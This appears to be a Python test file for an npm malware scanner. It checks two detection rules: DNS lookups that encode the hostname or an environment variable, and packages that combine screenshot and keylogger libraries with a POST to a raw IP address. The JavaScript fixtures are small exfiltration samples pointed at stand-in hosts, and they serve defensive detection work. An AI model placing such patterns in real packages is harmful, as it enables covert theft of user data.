"""Two npm behaviour rules written from reading dev-half malware (review 98, doc 34 section 11q): a DNS lookup whose name carries the host or
an environment value, and a capture library whose package also posts to a raw IP address (a package-scope composite: the parts may sit in
different files of one package)."""

from __future__ import annotations

import io
import tarfile
from pathlib import Path

from cordon_scanner import Scanner
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Severity

DNS_NAME = "SUSPECT.EXFIL.DNS_NAME_FROM_HOST.001"
CAPTURE_IP = "SUSPECT.EXFIL.CAPTURE_TO_RAW_IP.001"


class Kit:
    @staticmethod
    def scan(tmp_path: Path, files: dict[str, str], name: str = "p-1.0.0.tgz") -> list:
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
            for path, text in {
                "package.json": '{"name":"p","version":"1.0.0","main":"index.js"}',
                **files,
            }.items():
                data = text.encode()
                info = tarfile.TarInfo("package/" + path)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        target = tmp_path / name
        target.write_bytes(buffer.getvalue())
        return Scanner(Config.default().with_overrides(use_cache=False)).scan(target).findings

    @staticmethod
    def ids(findings: list) -> set[str]:
        return {f.rule_id for f in findings}


class TestDnsName:
    def test_a_lookup_whose_name_carries_the_hostname_blocks(self, tmp_path: Path) -> None:
        text = "const dns = require('dns');\nconst os = require('os');\ndns.lookup(os.hostname() + '.x.example.test', () => {});\n"
        assert DNS_NAME in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_a_template_with_an_environment_value_blocks(self, tmp_path: Path) -> None:
        text = "const dns = require('dns');\ndns.resolve4(`${process.env.USER}.x.example.test`, () => {});\n"
        assert DNS_NAME in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_a_lookup_of_a_fixed_name_beside_the_hostname_is_not_flagged(
        self, tmp_path: Path
    ) -> None:
        text = "const dns = require('dns');\nconst os = require('os');\nconst h = os.hostname();\ndns.lookup('example.org', () => {});\n"
        assert DNS_NAME not in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))


class TestCaptureToRawIp:
    CAPTURE = "const shot = require('screenshot-desktop');\nconst keys = require('node-global-key-listener');\nshot();\n"
    UPLOAD = "const axios = require('axios');\naxios.post('http://203.0.113.9:8080/u', { d: 1 });\n"

    def test_parts_split_across_two_files_of_one_package_block(self, tmp_path: Path) -> None:
        found = [
            f
            for f in Kit.scan(tmp_path, {"index.js": self.CAPTURE, "utils/api.js": self.UPLOAD})
            if f.rule_id == CAPTURE_IP
        ]
        assert found
        assert found[0].severity >= Severity.HIGH

    def test_both_parts_in_one_file_still_block(self, tmp_path: Path) -> None:
        assert CAPTURE_IP in Kit.ids(Kit.scan(tmp_path, {"index.js": self.CAPTURE + self.UPLOAD}))

    def test_the_same_parts_in_two_different_packages_do_not(self, tmp_path: Path) -> None:
        first = Kit.scan(tmp_path, {"index.js": self.CAPTURE}, "a-1.0.0.tgz")
        second = Kit.scan(tmp_path, {"index.js": self.UPLOAD}, "b-1.0.0.tgz")
        assert CAPTURE_IP not in Kit.ids(first) | Kit.ids(second)

    def test_a_post_to_a_named_host_is_not_flagged(self, tmp_path: Path) -> None:
        upload = (
            "const axios = require('axios');\naxios.post('https://api.example.org/u', { d: 1 });\n"
        )
        assert CAPTURE_IP not in Kit.ids(
            Kit.scan(tmp_path, {"index.js": self.CAPTURE, "api.js": upload})
        )
